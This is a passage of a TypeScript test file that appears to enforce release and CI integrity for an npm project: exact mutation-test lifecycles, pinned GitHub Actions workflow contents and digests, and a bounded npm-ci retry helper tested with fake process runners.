        const expectedValue = call?.arguments[0];
        const exactExpectedValue =
          typeof expected === "string"
            ? expectedValue !== undefined && ts.isStringLiteral(expectedValue) && expectedValue.text === expected
            : expectedValue !== undefined &&
              ts.isNumericLiteral(expectedValue) &&
              Number(expectedValue.text) === expected;
        return (
          call !== null &&
          call.questionDotToken === undefined &&
          call.arguments.length === 1 &&
          statusMatcher !== null &&
          statusMatcher.questionDotToken === undefined &&
          statusMatcher.name.text === "toBe" &&
          statusExpectCall !== null &&
          statusExpectCall.questionDotToken === undefined &&
          ts.isIdentifier(statusExpectCall.expression) &&
          statusExpectCall.expression.text === "expect" &&
          statusExpectCall.arguments.length === 1 &&
          statusExpectCall.arguments[0] === access &&
          exactExpectedValue
        );
      };
      const exactSeal =
        sealDeclaration !== null &&
        ts.isIdentifier(sealDeclaration.name) &&
        sealDeclaration.name.text === "releaseMutationProblems" &&
        sealList !== null &&
        (sealList.flags & ts.NodeFlags.Const) !== 0 &&
        sealStatement !== null &&
        sealStatement.parent === matrixCallback.body &&
        seal.getStart(sourceFile) > lastDeclarativeRegistrationEnd &&
        exactCleanSealAssertion;
      const execute = declarativeExecuteCalls[0];
      const executeStatement =
        execute !== undefined && ts.isExpressionStatement(execute.parent) && execute.parent.expression === execute
          ? execute.parent
          : null;
      const exactFullLifecycle =
        declarativeExecuteCalls.length === 1 &&
        declarativeExecuteThroughCalls.length === 0 &&
        declarativeExecuteRemainingCalls.length === 0 &&
        execute !== undefined &&
        executeStatement !== null &&
        executeStatement === statements[sealIndex + 2] &&
        execute.getStart(sourceFile) > seal.end &&
        exactExecutionAdapterArguments(execute, 0) &&
        declarativePhaseReads.length === 1 &&
        exactStatusAssertion(statements[sealIndex + 3], declarativePhaseReads[0], "executed") &&
        declarativeCaseExecutionReads.length === 1 &&
        exactStatusAssertion(statements[sealIndex + 4], declarativeCaseExecutionReads[0], declarativeCases) &&
        declarativeExpectationExecutionReads.length === 1 &&
        exactStatusAssertion(
          statements[sealIndex + 5],
          declarativeExpectationExecutionReads[0],
          declarativeExpectationIds.size
        );
      const executeThrough = declarativeExecuteThroughCalls[0];
      const executeRemaining = declarativeExecuteRemainingCalls[0];
      const executeThroughStatement =
        executeThrough !== undefined &&
        ts.isExpressionStatement(executeThrough.parent) &&
        executeThrough.parent.expression === executeThrough
          ? executeThrough.parent
          : null;
      const executeRemainingStatement =
        executeRemaining !== undefined &&
        ts.isExpressionStatement(executeRemaining.parent) &&
        executeRemaining.parent.expression === executeRemaining
          ? executeRemaining.parent
          : null;
      const executeRemainingIndex =
        executeRemainingStatement === null ? -1 : statements.indexOf(executeRemainingStatement);
      const boundary = executeThrough?.arguments[0];
      const boundaryIndexes =
        boundary !== undefined && ts.isIdentifier(boundary)
          ? declarativeCaseExecutionProfiles.flatMap((profile, index) =>
              profile.root === boundary.text ? [index] : []
            )
          : [];
      const boundaryIndex = boundaryIndexes.length === 1 ? boundaryIndexes[0] : undefined;
      const prefixExpectationExecutions =
        boundaryIndex === undefined
          ? -1
          : declarativeCaseExecutionProfiles
              .slice(0, boundaryIndex + 1)
              .reduce((total, profile) => total + profile.expectations, 0);
      const exactStagedLifecycle =
        declarativeExecuteCalls.length === 0 &&
        declarativeExecuteThroughCalls.length === 1 &&
        declarativeExecuteRemainingCalls.length === 1 &&
        declarativeCaseExecutionProfiles.length === declarativeCases &&
        executeThrough !== undefined &&
        executeThroughStatement !== null &&
        executeThroughStatement === statements[sealIndex + 2] &&
        executeThrough.getStart(sourceFile) > seal.end &&
        exactExecutionAdapterArguments(executeThrough, 1) &&
        boundaryIndex !== undefined &&
        boundaryIndex < declarativeCaseExecutionProfiles.length - 1 &&
        declarativePhaseReads.length === 2 &&
        exactStatusAssertion(statements[sealIndex + 3], declarativePhaseReads[0], "partially-executed") &&
        declarativeCaseExecutionReads.length === 2 &&
        exactStatusAssertion(statements[sealIndex + 4], declarativeCaseExecutionReads[0], boundaryIndex + 1) &&
        declarativeExpectationExecutionReads.length === 2 &&
        exactStatusAssertion(
          statements[sealIndex + 5],
          declarativeExpectationExecutionReads[0],
          prefixExpectationExecutions
        ) &&
        executeRemaining !== undefined &&
        executeRemaining.arguments.length === 0 &&
        executeRemainingStatement !== null &&
        executeRemainingIndex > sealIndex + 5 &&
        executeRemaining.getStart(sourceFile) > executeThrough.end &&
        exactStatusAssertion(statements[executeRemainingIndex + 1], declarativePhaseReads[1], "executed") &&
        exactStatusAssertion(
          statements[executeRemainingIndex + 2],
          declarativeCaseExecutionReads[1],
          declarativeCases
        ) &&
        exactStatusAssertion(
          statements[executeRemainingIndex + 3],
          declarativeExpectationExecutionReads[1],
          declarativeExpectationIds.size
        );
      exactLifecycle = exactLifecycle && exactSeal && (exactFullLifecycle || exactStagedLifecycle);
    } else exactLifecycle = false;
    if (!exactLifecycle) {
      problems.push(
        "release mutation declarative plan requires one top-level clean seal assertion and one exact full execute lifecycle or one exact nonterminal executeThrough/partial-status/executeRemaining/final-status lifecycle after all registrations"
      );
    }
  } else if (
    declarativeSealCalls.length !== 0 ||
    declarativeExecuteCalls.length !== 0 ||
    declarativeExecuteThroughCalls.length !== 0 ||
    declarativeExecuteRemainingCalls.length !== 0 ||
    declarativePhaseReads.length !== 0 ||
    declarativeCaseExecutionReads.length !== 0 ||
    declarativeExpectationExecutionReads.length !== 0
  ) {
    problems.push("release mutation declarative lifecycle checks cannot exist without declarative registrations");
  }
  if (
    hybridFirst !== RELEASE_MUTATION_PROJECT_FIRST_COUNT ||
    hybridAll !== RELEASE_MUTATION_PROJECT_ALL_COUNT ||
    hybridFirst + hybridAll !== RELEASE_MUTATION_PROJECT_TOTAL_COUNT
  ) {
    problems.push(
      `release mutation hybrid inventory expected ${RELEASE_MUTATION_PROJECT_FIRST_COUNT} first / ${RELEASE_MUTATION_PROJECT_ALL_COUNT} all, found ${hybridFirst} first / ${hybridAll} all (legacy ${projectFirst}/${projectAll}; declarative ${declarativeFirst}/${declarativeAll}; cases ${declarativeCases})`
    );
  }
  if (outside !== 0) {
    problems.push(`release mutation helpers outside the reviewed matrix/self-control callback: ${outside}`);
  }
  problems.push(...nonStraightLineProjectCalls);
  return problems;
}

const releaseMutationInventoryBootstrapProblems = releaseMutationInventoryProblems(
  readFileSync(new URL("./release-integrity.test.ts", import.meta.url), "utf8")
);
if (releaseMutationInventoryBootstrapProblems.length !== 0) {
  throw new Error(
    `release mutation inventory bootstrap failed:\n${releaseMutationInventoryBootstrapProblems.join("\n")}`
  );
}
const releaseTransactionExpectationIdentityBootstrapProblems = releaseTransactionExpectationIdentityProblems(
  readFileSync(new URL("./release-integrity.test.ts", import.meta.url), "utf8")
);
if (releaseTransactionExpectationIdentityBootstrapProblems.length !== 0) {
  throw new Error(
    `release transaction expectation identity bootstrap failed:\n${releaseTransactionExpectationIdentityBootstrapProblems.join("\n")}`
  );
}

function exactNpmCiRecord(value: unknown, expected: Readonly<Record<string, unknown>> | undefined): boolean {
  if (expected === undefined) return value === undefined;
  const record = yamlRecord(value);
  if (record === null) return false;
  const actualKeys = Object.keys(record).sort();
  const expectedKeys = Object.keys(expected).sort();
  return (
    JSON.stringify(actualKeys) === JSON.stringify(expectedKeys) &&
    expectedKeys.every((key) => record[key] === expected[key])
  );
}

function stableNpmCiWorkflowValue(value: unknown): unknown {
  if (Array.isArray(value)) return value.map(stableNpmCiWorkflowValue);
  const record = yamlRecord(value);
  if (record === null) return value;
  return Object.fromEntries(
    Object.keys(record)
      .sort()
      .map((key) => [key, stableNpmCiWorkflowValue(record[key])])
  );
}

function npmCiWorkflowValueDigest(value: unknown): string {
  const json = JSON.stringify(stableNpmCiWorkflowValue(value));
  if (json === undefined) throw new Error("workflow digest input must be JSON-serializable");
  return createHash("sha256").update(json, "utf8").digest("hex");
}

function npmCiPreinstallDigest(identity: string, steps: readonly YamlRecord[]): string {
  if (identity !== "ci.yml#lint") return npmCiWorkflowValueDigest(steps);
  let carrierCount = 0;
  const normalizedSteps = steps.map((step) => {
    if (typeof step.run !== "string") return step;
    const matches = [...step.run.matchAll(/^expected_manifest_sha=[0-9a-f]{64}$/gmu)];
    carrierCount += matches.length;
    const carrierMatch = matches[0];
    const carrier = carrierMatch?.[0];
    const carrierIndex = carrierMatch?.index;
    if (matches.length !== 1 || carrier === undefined || carrierIndex === undefined) return step;
    const carrierPrefix = step.run.slice(0, carrierIndex);
    const carrierSuffix = step.run.slice(carrierIndex + carrier.length);
    return {
      ...step,
      run: `${carrierPrefix}expected_manifest_sha=<normalized>${carrierSuffix}`
    };
  });
  return npmCiWorkflowValueDigest(carrierCount === 1 ? normalizedSteps : steps);
}

function npmCiHelperNumericPolicyProblems(source: string): string[] {
  const match =
    /export const NPM_CI_RETRY_POLICY = Object\.freeze\(\{\s*attempts:\s*([0-9_]+),\s*attemptTimeoutMs:\s*([0-9_]+),\s*windowsAttempts:\s*([0-9_]+),\s*windowsAttemptTimeoutMs:\s*([0-9_]+),\s*killGraceMs:\s*([0-9_]+),\s*retryDelayMs:\s*([0-9_]+),?\s*\}\);/u.exec(
      source
    );
  const policy = (match?.slice(1) ?? []).map((value) => Number.parseInt(value.split("_").join(""), 10));
  const [attempts, attemptTimeoutMs, windowsAttempts, windowsAttemptTimeoutMs, killGraceMs, retryDelayMs] = policy;
  const configuredMaximumMs =
    attempts === undefined ||
    attemptTimeoutMs === undefined ||
    windowsAttempts === undefined ||
    windowsAttemptTimeoutMs === undefined ||
    killGraceMs === undefined ||
    retryDelayMs === undefined
      ? Number.NaN
      : Math.max(
          attempts * (attemptTimeoutMs + killGraceMs) + (attempts - 1) * retryDelayMs,
          windowsAttempts * (windowsAttemptTimeoutMs + killGraceMs) + (windowsAttempts - 1) * retryDelayMs
        );
  return attempts === 3 &&
    attemptTimeoutMs === 60_000 &&
    windowsAttempts === 1 &&
    windowsAttemptTimeoutMs === 180_000 &&
    killGraceMs === 10_000 &&
    retryDelayMs === 15_000 &&
    configuredMaximumMs === 240_000
    ? []
    : [NPM_CI_HELPER_POLICY_PROBLEM];
}

function npmCiHelperPolicyProblems(source: string, entrypointSource: string): string[] {
  return npmCiHelperNumericPolicyProblems(source).length === 0 &&
    createHash("sha256").update(source, "utf8").digest("hex") === NPM_CI_HELPER_SOURCE_SHA256 &&
    createHash("sha256").update(entrypointSource, "utf8").digest("hex") === NPM_CI_ENTRYPOINT_SOURCE_SHA256
    ? []
    : [NPM_CI_HELPER_POLICY_PROBLEM];
}

function npmCiWorkflowProblems(workflows: ReadonlyMap<string, string>): string[] {
  const problems: string[] = [];
  const parsed = new Map<string, YamlRecord>();
  for (const [filename, source] of workflows) {
    try {
      const document = yamlRecord(load(source));
      if (document === null) problems.push(`${filename} must remain one YAML mapping`);
      else {
        parsed.set(filename, document);
        if (
          NPM_CI_WORKFLOW_JOB_TIMEOUTS.some(([expectedFilename]) => expectedFilename === filename) &&
          (document.env !== undefined || document.defaults !== undefined)
        ) {
          problems.push(`${NPM_CI_WORKFLOW_PROBLEM}: workflow boundary drifted in ${filename}`);
        }
      }
    } catch {
      problems.push(`${filename} must remain valid YAML`);
    }
  }

  let helperCount = 0;
  let helperTokenCount = 0;
  let auditTokenCount = 0;
  const observedNpmCommandIdentities = new Set<string>();
  const expectedIdentities = new Set(NPM_CI_WORKFLOW_JOB_TIMEOUTS.map(([file, job]) => `${file}#${job}`));
  const expectedAuditIdentities = new Set(["ci.yml#audit", "release.yml#verify"]);
  for (const [filename, document] of parsed) {
    const jobs = yamlRecord(document.jobs) ?? {};
    for (const [jobId, value] of Object.entries(jobs)) {
      const job = yamlRecord(value);
      if (job === null) continue;
      const steps = yamlSteps(job);
      const helperSteps = steps.filter((step) => step.run === NPM_CI_HELPER_COMMAND);
      helperCount += helperSteps.length;
      if (helperSteps.length > 0 && !expectedIdentities.has(`${filename}#${jobId}`)) {
        problems.push(`${NPM_CI_WORKFLOW_PROBLEM}: unexpected ${filename}#${jobId}`);
      }
      const helperTokenSteps = steps.filter(
        (step) => typeof step.run === "string" && /scripts\/npm-ci-with-retry\.mjs\b/u.test(step.run)
      );
      helperTokenCount += helperTokenSteps.reduce(
        (count, step) =>
          count +
          (typeof step.run === "string" ? [...step.run.matchAll(/scripts\/npm-ci-with-retry\.mjs\b/gu)].length : 0),
        0
      );
      if (
        helperTokenSteps.some(
          (step) => step.run !== NPM_CI_HELPER_COMMAND || !expectedIdentities.has(`${filename}#${jobId}`)
        )
      ) {
        problems.push(`${NPM_CI_WORKFLOW_PROBLEM}: noncanonical helper in ${filename}#${jobId}`);
      }
      if (steps.some((step) => typeof step.run === "string" && /npm/iu.test(step.run))) {
        const npmCommands = steps
          .filter((step) => typeof step.run === "string" && /npm/iu.test(step.run))
          .map((step) => ({ name: typeof step.name === "string" ? step.name : null, run: step.run }));
        const identity = `${filename}#${jobId}`;
        observedNpmCommandIdentities.add(identity);
        if (npmCiWorkflowValueDigest(npmCommands) !== NPM_CI_COMMAND_DIGESTS.get(identity)) {
          problems.push(`${NPM_CI_WORKFLOW_PROBLEM}: literal npm command inventory drifted in ${identity}`);
        }
      }
      const auditTokenSteps = steps.filter((step) => typeof step.run === "string" && /\bcheck:audit\b/u.test(step.run));
      auditTokenCount += auditTokenSteps.reduce(
        (count, step) =>
          count + (typeof step.run === "string" ? [...step.run.matchAll(/\bcheck:audit\b/gu)].length : 0),
        0
      );
      if (
        auditTokenSteps.some(
          (step) => step.run !== NPM_CI_AUDIT_COMMAND || !expectedAuditIdentities.has(`${filename}#${jobId}`)
        )
      ) {
        problems.push(`${NPM_CI_WORKFLOW_PROBLEM}: unbounded check:audit in ${filename}#${jobId}`);
      }
    }
  }

  for (const [filename, jobId, expectedTimeout] of NPM_CI_WORKFLOW_JOB_TIMEOUTS) {
    const document = parsed.get(filename);
    const job = yamlRecord(yamlRecord(document?.jobs)?.[jobId]);
    if (job === null) {
      problems.push(`${NPM_CI_WORKFLOW_PROBLEM}: missing ${filename}#${jobId}`);
      continue;
    }
    const steps = yamlSteps(job);
    const helperSteps = steps.filter((step) => step.run === NPM_CI_HELPER_COMMAND);
    const helper = helperSteps[0];
    const helperIndex = helper === undefined ? -1 : steps.indexOf(helper);
    const identity = `${filename}#${jobId}`;
    const preinstallDigest = helperIndex < 0 ? "" : npmCiPreinstallDigest(identity, steps.slice(0, helperIndex));
    const setupIndexes = steps
      .map((step, index) =>
        typeof step.uses === "string" && /^actions\/setup-node@[0-9a-f]{40}$/u.test(step.uses) ? index : -1
      )
      .filter((index) => index >= 0);
    const setupStep = setupIndexes.length === 1 ? steps[setupIndexes[0] ?? -1] : undefined;
    const defaults = yamlRecord(job.defaults);
    const defaultRun = yamlRecord(defaults?.run);
    const expectsBashDefault = NPM_CI_BASH_DEFAULT_JOBS.has(identity);
    const defaultBoundaryIsExact = expectsBashDefault
      ? defaults !== null &&
        JSON.stringify(Object.keys(defaults).sort()) === JSON.stringify(["run"]) &&
        defaultRun !== null &&
        JSON.stringify(Object.keys(defaultRun).sort()) === JSON.stringify(["shell"]) &&
        defaultRun.shell === "bash"
      : job.defaults === undefined;
    const expectedContinueOnError = identity === "ci.yml#test-macos" ? true : undefined;
    const expectedIf =
      identity === "ci.yml#smoke"
        ? NPM_CI_ALWAYS_CONDITION
        : identity === "publish-docs.yml#build"
          ? NPM_CI_MAIN_REF_CONDITION
          : undefined;
    if (
      job["timeout-minutes"] !== expectedTimeout ||
      job["runs-on"] !== NPM_CI_JOB_RUNNERS.get(identity) ||
      preinstallDigest !== NPM_CI_PREINSTALL_DIGESTS.get(identity) ||
      helperSteps.length !== 1 ||
      JSON.stringify(Object.keys(helper ?? {}).sort()) !== JSON.stringify(["name", "run"]) ||
      helper?.name !== NPM_CI_INSTALL_STEP_NAME ||
      setupIndexes.length !== 1 ||
      JSON.stringify(Object.keys(setupStep ?? {}).sort()) !== JSON.stringify(["uses", "with"]) ||
      !exactNpmCiRecord(setupStep?.with, NPM_CI_SETUP_INPUTS.get(identity)) ||
      (setupIndexes[0] ?? Number.MAX_SAFE_INTEGER) >= helperIndex ||
      job["continue-on-error"] !== expectedContinueOnError ||
      job.if !== expectedIf ||
      !defaultBoundaryIsExact ||
      !exactNpmCiRecord(job.env, NPM_CI_JOB_ENVIRONMENTS.get(identity)) ||
      job.container !== undefined ||
      job.services !== undefined
    ) {
      problems.push(`${NPM_CI_WORKFLOW_PROBLEM}: invalid ${filename}#${jobId}`);
    }
  }
  if (helperCount !== NPM_CI_WORKFLOW_JOB_TIMEOUTS.length) {
    problems.push(
      `${NPM_CI_WORKFLOW_PROBLEM}: expected ${NPM_CI_WORKFLOW_JOB_TIMEOUTS.length} helpers, found ${helperCount}`
    );
  }
  if (helperTokenCount !== NPM_CI_WORKFLOW_JOB_TIMEOUTS.length) {
    problems.push(
      `${NPM_CI_WORKFLOW_PROBLEM}: expected ${NPM_CI_WORKFLOW_JOB_TIMEOUTS.length} helper command tokens, found ${helperTokenCount}`
    );
  }
  for (const identity of NPM_CI_COMMAND_DIGESTS.keys()) {
    if (!observedNpmCommandIdentities.has(identity)) {
      problems.push(`${NPM_CI_WORKFLOW_PROBLEM}: literal npm command inventory missing in ${identity}`);
    }
  }

  let boundedAuditCount = 0;
  for (const [filename, jobId] of [
    ["ci.yml", "audit"],
    ["release.yml", "verify"]
  ] as const) {
    const job = yamlRecord(yamlRecord(parsed.get(filename)?.jobs)?.[jobId]);
    const steps = yamlSteps(job ?? {});
    const boundedAuditSteps = steps.filter((step) => step.run === NPM_CI_AUDIT_COMMAND);
    boundedAuditCount += boundedAuditSteps.length;
    const boundedAudit = boundedAuditSteps[0];
    const installIndex = steps.findIndex((step) => step.run === NPM_CI_HELPER_COMMAND);
    const auditIndex = boundedAudit === undefined ? -1 : steps.indexOf(boundedAudit);
    const preauditDigest = auditIndex < 0 ? "" : npmCiWorkflowValueDigest(steps.slice(0, auditIndex));
    if (
      job?.["runs-on"] !== "ubuntu-latest" ||
      boundedAuditSteps.length !== 1 ||
      auditIndex <= installIndex ||
      preauditDigest !== NPM_CI_PREAUDIT_DIGESTS.get(`${filename}#${jobId}`) ||
      boundedAudit?.name !== "Audit source and published-consumer dependency graphs" ||
      JSON.stringify(Object.keys(boundedAudit ?? {}).sort()) !== JSON.stringify(["name", "run"])
    ) {
      problems.push(`${NPM_CI_WORKFLOW_PROBLEM}: invalid bounded audit in ${filename}#${jobId}`);
    }
  }
  if (boundedAuditCount !== 2) {
    problems.push(`${NPM_CI_WORKFLOW_PROBLEM}: expected 2 bounded audits, found ${boundedAuditCount}`);
  }
  if (auditTokenCount !== 2) {
    problems.push(`${NPM_CI_WORKFLOW_PROBLEM}: expected 2 audit command tokens, found ${auditTokenCount}`);
  }
  return problems;
}

function mutateNpmCiWorkflow(
  workflows: ReadonlyMap<string, string>,
  filename: string,
  mutate: (document: YamlRecord) => void
): ReadonlyMap<string, string> {
  const source = workflows.get(filename);
  if (source === undefined) throw new Error(`missing workflow mutation source ${filename}`);
  const document = yamlRecord(JSON.parse(JSON.stringify(load(source))));
  if (document === null) throw new Error(`workflow mutation source ${filename} must be one mapping`);
  mutate(document);
  return new Map(workflows).set(filename, JSON.stringify(document));
}

function mutableNpmCiJob(document: YamlRecord, jobId: string): YamlRecord {
  const job = yamlRecord(yamlRecord(document.jobs)?.[jobId]);
  if (job === null) throw new Error(`missing workflow mutation job ${jobId}`);
  return job;
}

function mutableNpmCiInstallStep(job: YamlRecord): YamlRecord {
  const step = yamlSteps(job).find((candidate) => candidate.run === NPM_CI_HELPER_COMMAND);
  if (step === undefined) throw new Error("missing canonical workflow install step");
  return step;
}

async function assertNpmCiWorkflowContract(): Promise<void> {
  const contractFixtureSource = readFileSync(
    new URL("./npm-ci-workflow-contract-fixtures.ts", import.meta.url),
    "utf8"
  );
  expect(createHash("sha256").update(contractFixtureSource, "utf8").digest("hex")).toBe(NPM_CI_CONTRACT_FIXTURE_SHA256);
  const workflowDirectory = new URL("../.github/workflows/", import.meta.url);
  const workflowSources = new Map(
    readdirSync(workflowDirectory)
      .filter((name) => /\.ya?ml$/u.test(name))
      .sort()
      .map((name) => [name, readFileSync(new URL(name, workflowDirectory), "utf8")] as const)
  );
  const helperSource = readFileSync(new URL("../scripts/npm-ci-with-retry.mjs", import.meta.url), "utf8");
  const entrypointSource = readFileSync(new URL("../scripts/lib/entrypoint.mjs", import.meta.url), "utf8");
  const failNpmCiControl = (message: string): never => {
    throw new Error(message);
  };
  const expectProblemFragments = (problems: readonly string[], fragments: readonly string[]): void => {
    for (const fragment of fragments) {
      expect(
        problems.some((problem) => problem.includes(fragment)),
        fragment
      ).toBe(true);
    }
  };
  expect(npmCiHelperPolicyProblems(helperSource, entrypointSource)).toEqual([]);
  const mutateSourceOnce = (source: string, needle: string, replacement: string): string => {
    const index = source.indexOf(needle);
    if (index < 0 || source.indexOf(needle, index + needle.length) >= 0) {
      throw new Error(`helper wiring control requires one exact anchor: ${needle}`);
    }
    return source.slice(0, index) + replacement + source.slice(index + needle.length);
  };
  const mutateHelperWiring = (needle: string, replacement: string): string =>
    mutateSourceOnce(helperSource, needle, replacement);
  for (const [needle, replacement] of [
    ["processSpec: options.runtime?.processSpec ?? npmCiProcessSpec,", "processSpec: options.runtime?.processSpec,"],
    ["const spec = runtime.processSpec();", "const spec = npmCiProcessSpec();"],
    ["const attemptRunner = options.attemptRunner ?? runNpmCiAttempt;", "const attemptRunner = options.attemptRunner;"],
    ["await runNpmCiWithRetry({ signal: controller.signal });", "await runNpmCiAttempt();"],
    ["if (isEntrypoint(import.meta.url)) await main();", "if (false) await main();"]
  ] as const) {
    expect(npmCiHelperPolicyProblems(mutateHelperWiring(needle, replacement), entrypointSource)).toEqual([
      NPM_CI_HELPER_POLICY_PROBLEM
    ]);
  }
  const passiveMainDecoy =
    mutateHelperWiring("await runNpmCiWithRetry({ signal: controller.signal });", "await runNpmCiAttempt();") +
    "\n// await runNpmCiWithRetry({ signal: controller.signal });\n";
  expect(npmCiHelperPolicyProblems(passiveMainDecoy, entrypointSource)).toEqual([NPM_CI_HELPER_POLICY_PROBLEM]);
  const disabledEntrypoint = mutateSourceOnce(
    entrypointSource,
    "return realpathSync(process.argv[1]) === realpathSync(fileURLToPath(importMetaUrl));",
    "return false;"
  );
  expect(npmCiHelperPolicyProblems(helperSource, disabledEntrypoint)).toEqual([NPM_CI_HELPER_POLICY_PROBLEM]);
  const syntheticPolicy = (
    attempts: number,
    attemptTimeoutMs: number,
    windowsAttempts: number,
    windowsAttemptTimeoutMs: number,
    killGraceMs: number,
    retryDelayMs: number
  ) =>
    `export const NPM_CI_RETRY_POLICY = Object.freeze({\n` +
    `  attempts: ${attempts},\n` +
    `  attemptTimeoutMs: ${attemptTimeoutMs},\n` +
    `  windowsAttempts: ${windowsAttempts},\n` +
    `  windowsAttemptTimeoutMs: ${windowsAttemptTimeoutMs},\n` +
    `  killGraceMs: ${killGraceMs},\n` +
    `  retryDelayMs: ${retryDelayMs}\n` +
    `});\n`;
  for (const invalidPolicy of [
    syntheticPolicy(4, 60_000, 1, 180_000, 10_000, 15_000),
    syntheticPolicy(3, 0, 1, 180_000, 10_000, 15_000),
    syntheticPolicy(3, 60_000, 2, 180_000, 10_000, 15_000),
    syntheticPolicy(3, 60_000, 1, 60_000, 10_000, 15_000),
    syntheticPolicy(3, 60_000, 1, 180_000, 0, 15_000),
    syntheticPolicy(3, 60_000, 1, 180_000, 10_000, 0)
  ]) {
    expect(npmCiHelperNumericPolicyProblems(invalidPolicy)).toEqual([NPM_CI_HELPER_POLICY_PROBLEM]);
  }
  expect(NPM_CI_RETRY_POLICY).toEqual({
    attempts: 3,
    attemptTimeoutMs: 60_000,
    windowsAttempts: 1,
    windowsAttemptTimeoutMs: 180_000,
    killGraceMs: 10_000,
    retryDelayMs: 15_000
  });
  expect(Object.isFrozen(NPM_CI_RETRY_POLICY)).toBe(true);
  expect(helperSource).toContain('if (process.argv.length !== 2) throw new Error("usage:');
  expect(
    Math.max(
      NPM_CI_RETRY_POLICY.attempts * (NPM_CI_RETRY_POLICY.attemptTimeoutMs + NPM_CI_RETRY_POLICY.killGraceMs) +
        (NPM_CI_RETRY_POLICY.attempts - 1) * NPM_CI_RETRY_POLICY.retryDelayMs,
      NPM_CI_RETRY_POLICY.windowsAttempts *
        (NPM_CI_RETRY_POLICY.windowsAttemptTimeoutMs + NPM_CI_RETRY_POLICY.killGraceMs) +
        (NPM_CI_RETRY_POLICY.windowsAttempts - 1) * NPM_CI_RETRY_POLICY.retryDelayMs
    )
  ).toBe(240_000);
  expect(
    NPM_CI_RETRY_POLICY.windowsAttempts *
      (NPM_CI_RETRY_POLICY.windowsAttemptTimeoutMs + NPM_CI_RETRY_POLICY.killGraceMs)
  ).toBe(190_000);

  const retryLog = { log: () => {}, warn: () => {} };
  let successfulAttemptCalls = 0;
  const successfulWaits: number[] = [];
  await expect(
    runNpmCiWithRetry({
      platform: "linux",
      attemptRunner: async () => {
        successfulAttemptCalls++;
        return { ok: successfulAttemptCalls === 3, timedOut: false, code: 1, signal: null, error: null };
      },
      wait: async (ms: number) => {
        successfulWaits.push(ms);
      },
      log: retryLog
    })
  ).resolves.toBe(3);
  expect(successfulAttemptCalls).toBe(3);
  expect(successfulWaits).toEqual([15_000, 15_000]);

  let shortCircuitAttemptCalls = 0;
  const shortCircuitWaits: number[] = [];
  await expect(
    runNpmCiWithRetry({
      platform: "linux",
      attemptRunner: async () => {
        shortCircuitAttemptCalls++;
        return { ok: shortCircuitAttemptCalls === 2, timedOut: false, code: 1, signal: null, error: null };
      },
      wait: async (ms: number) => {
        shortCircuitWaits.push(ms);
      },
      log: retryLog
    })
  ).resolves.toBe(2);
  expect(shortCircuitAttemptCalls).toBe(2);
  expect(shortCircuitWaits).toEqual([15_000]);

  let exhaustedAttemptCalls = 0;
  const exhaustedWaits: number[] = [];
  await expect(
    runNpmCiWithRetry({
      platform: "linux",
      attemptRunner: async () => {
        exhaustedAttemptCalls++;
        return { ok: false, timedOut: true, code: null, signal: "SIGKILL", error: null };
      },
      wait: async (ms: number) => {
        exhaustedWaits.push(ms);
      },
      log: retryLog
    })
  ).rejects.toThrow(/failed after 3 attempts \(timed out\)/u);
  expect(exhaustedAttemptCalls).toBe(3);
  expect(exhaustedWaits).toEqual([15_000, 15_000]);

  const npmSpecScratch = createOwnedScratch();
  try {
    const posixRuntime = join(npmSpecScratch.path, "posix-runtime");
    const posixExec = join(posixRuntime, "bin", "node");
    const posixCli = join(posixRuntime, "lib", "node_modules", "npm", "bin", "npm-cli.js");
    mkdirSync(join(posixRuntime, "bin"), { recursive: true });
    mkdirSync(join(posixRuntime, "lib", "node_modules", "npm", "bin"), { recursive: true });
    writeFileSync(posixExec, "");
    writeFileSync(posixCli, "");
    expect(npmCiProcessSpec(posixExec, "darwin")).toEqual({
      command: posixExec,
      args: [realpathSync(posixCli), "ci", "--no-audit", "--no-fund"]
    });

    const windowsRuntime = join(npmSpecScratch.path, "windows-runtime");
    const windowsExec = join(windowsRuntime, "node.exe");
    const windowsCli = join(windowsRuntime, "node_modules", "npm", "bin", "npm-cli.js");
    mkdirSync(join(windowsRuntime, "node_modules", "npm", "bin"), { recursive: true });
    writeFileSync(windowsExec, "");
    writeFileSync(windowsCli, "");
    const windowsSpec = npmCiProcessSpec(windowsExec, "win32");
    expect(windowsSpec).toEqual({
      command: windowsExec,
      args: [realpathSync(windowsCli), "ci", "--no-audit", "--no-fund"]
    });
    expect(JSON.stringify(windowsSpec)).not.toMatch(/npm\.cmd|cmd\.exe/iu);

    const missingRuntime = join(npmSpecScratch.path, "missing-runtime");
    const missingExec = join(missingRuntime, "bin", "node");
    mkdirSync(join(missingRuntime, "bin"), { recursive: true });
    writeFileSync(missingExec, "");
    expect(() => npmCiProcessSpec(missingExec, "linux")).toThrow(
      "npm CLI is not colocated with the active Node runtime (linux)"
    );
  } finally {
    removeOwnedScratch(npmSpecScratch);
  }
  const childListeners = new Map<string, (...args: unknown[]) => void>();
  const spawnCalls: Array<{ command: string; args: string[]; options: Record<string, unknown> }> = [];
  const fakeChild = {
    pid: 12_345,
    once(event: string, listener: (...args: unknown[]) => void) {
      childListeners.set(event, listener);
      return this;
    }
  };
  const cleanAttempt = runNpmCiAttempt({
    platform: "linux",
    runtime: {
      processSpec: () => ({
        command: process.execPath,
        args: ["/fixed/npm-cli.js", "ci", "--no-audit", "--no-fund"]
      }),
      spawn: (command: string, args: string[], options: Record<string, unknown>) => {
        spawnCalls.push({ command, args, options });
        queueMicrotask(() => childListeners.get("exit")?.(0, null));
        return fakeChild;
      },
      setTimeout: () => 1,
      clearTimeout: () => {},
      kill: (_pid: number, signal: number | NodeJS.Signals) => {
        if (signal !== 0) failNpmCiControl("a successful attempt must not signal its process group");
        throw Object.assign(new Error("group is gone"), { code: "ESRCH" });
      },
      taskkill: () => failNpmCiControl("a Linux attempt must not invoke taskkill")
    }
  });
  await expect(cleanAttempt).resolves.toMatchObject({ ok: true, timedOut: false, code: 0, signal: null });
  expect(spawnCalls).toHaveLength(1);
  expect(spawnCalls[0]?.command).toBe(process.execPath);
  expect(spawnCalls[0]?.args).toEqual(["/fixed/npm-cli.js", "ci", "--no-audit", "--no-fund"]);
  expect(spawnCalls[0]?.options).toMatchObject({
    detached: true,
    shell: false,
    stdio: "inherit",
    windowsHide: true
  });

  const noSuchNpmCiProcess = () => Object.assign(new Error("process group is gone"), { code: "ESRCH" });
  const createNpmCiChild = (pid: number) => {
    const listeners = new Map<string, (...args: unknown[]) => void>();
    const child = {
      pid,
      once(event: string, listener: (...args: unknown[]) => void) {
        listeners.set(event, listener);
        return this;
      }
    };
    return {
      child,
      exit(code: number | null, signal: NodeJS.Signals | null) {
        const listener = listeners.get("exit");
